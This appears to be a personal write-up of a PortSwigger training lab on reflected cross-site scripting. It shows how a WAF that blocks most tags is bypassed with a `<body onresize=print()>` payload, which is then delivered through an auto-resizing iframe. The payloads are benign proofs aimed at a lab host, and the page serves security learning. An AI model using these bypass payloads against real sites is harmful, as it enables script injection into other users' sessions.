---
title: "XSS Reflected in HTML with Blocked Tags | PortSwigger"
description: >-
  XSS Reflected in HTML with Blocked Tags notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# XSS Reflected in HTML with Blocked Tags

### Reflected XSS Into HTML Context with Most Tags and Attributes Blocked

{% embed URL="https://portswigger.net/web-security/cross-site-scripting/contexts/lab-HTML-context-with-most-tags-and-attributes-blocked" %}

This lab contains a reflected XSS vulnerability in the search feature, but an Application Firewall (WAF) blocks the most common XSS vectors. /
To solve the lab, you must bypass the WAF and trigger the `print()` function.

* Trying classic payloads like `<h1>test</h1>`, `<img` or `<script` the answer is: "Tag is not allowed".

```html
<h1>test</h1>
<img
<script
...
```

<figure><img src="../../.gitbook/assets/{FDEFD10E-15D9-4AA6-A8D8-994D16FE6FB8}.png" alt=""><figcaption></figcaption></figure>

* I intercepted the page with Burp Suite and launched a mailing via Intruder.

<figure><img src="../../.gitbook/assets/{B68E8A9C-1169-47D0-A82D-D0A7D50DF3C8}.png" alt=""><figcaption></figcaption></figure>

I copied the types of event attributes (event handlers) and tested several of them into the cheatsheet of portswigger.

<figure><img src="../../.gitbook/assets/{EDCFB912-406E-4722-9A0E-22D04169E2B8}.png" alt=""><figcaption></figcaption></figure>

* J

<figure><img src="../../.gitbook/assets/{683E13E5-91F9-43CB-A820-ED7531B53CCA}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{88432B46-F621-4EB3-9F05-27A494541B3E}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{6F04B0B4-2A6A-4B65-8C1A-D83E047EABCB}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{ACB2C322-734E-46DE-82D1-9FFD265ADDEE}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{80BCDCAA-7280-48E9-B741-DAEA11C77277}.png" alt=""><figcaption></figcaption></figure>

```
<body test=1>
```

<figure><img src="../../.gitbook/assets/{3C54AE6F-BB39-40F9-9EBA-2A330CD5CE85}.png" alt=""><figcaption></figcaption></figure>

* I have filtered/tried several attributes of events and I have focused on `onresize`.

```javascript
<body onresize=alert(0)>
```

Payload tested and operated:

* Direct injection: `<body onresize=alert(0)>` — by resize (zoom wheel) alert appears.

<figure><img src="../../.gitbook/assets/{1D3850E3-B9F1-4B5B-8B33-8E81B9D72F93}.png" alt=""><figcaption></figcaption></figure>

Final goal: Call `print()` instead of `alert()`:

```javascript
<body onresize=print()>
```

<figure><img src="../../.gitbook/assets/{AEF30A82-BE9C-4936-8F00-A31186A9E76D}.png" alt=""><figcaption></figcaption></figure>

URL exploit sent to victim:

```javascript
https://0a8500230379f8e980d8032300850075.web-security-academy.net/?search=
```

Delivery via iframe and automatic trigger:

* To force the `onresize` event to load in the frame, the width of the frame is changed from its `onload` attribute:

{% code overflow="wrap" %}
```javascript
<iframe src="https://0a8500230379f8e980d8032300850075.web-security-academy.net/?search=<body+onresize%3Dprint()>"</iframe>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{FF3EE0E1-7039-49F7-BA80-331D36E8E7AD}.png" alt=""><figcaption></figcaption></figure>

and version with width adjustment at loading:

{% code overflow="wrap" %}
```javascript
<iframe id="myframe" src="https://0a8500230379f8e980d8032300850075.web-security-academy.net/?search=<body+onresize%3Dprint()>" onload=this.style.width='100px'></iframe>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{928F5094-88FF-4997-BF4E-64828C5932D1}.png" alt=""><figcaption></figcaption></figure>

Summary: WAF bypass by injecting an authorized event attribute (`onresize`) that calls `print()`, then delivery via iframe with `onload` that changes the size to trigger `onresize`.
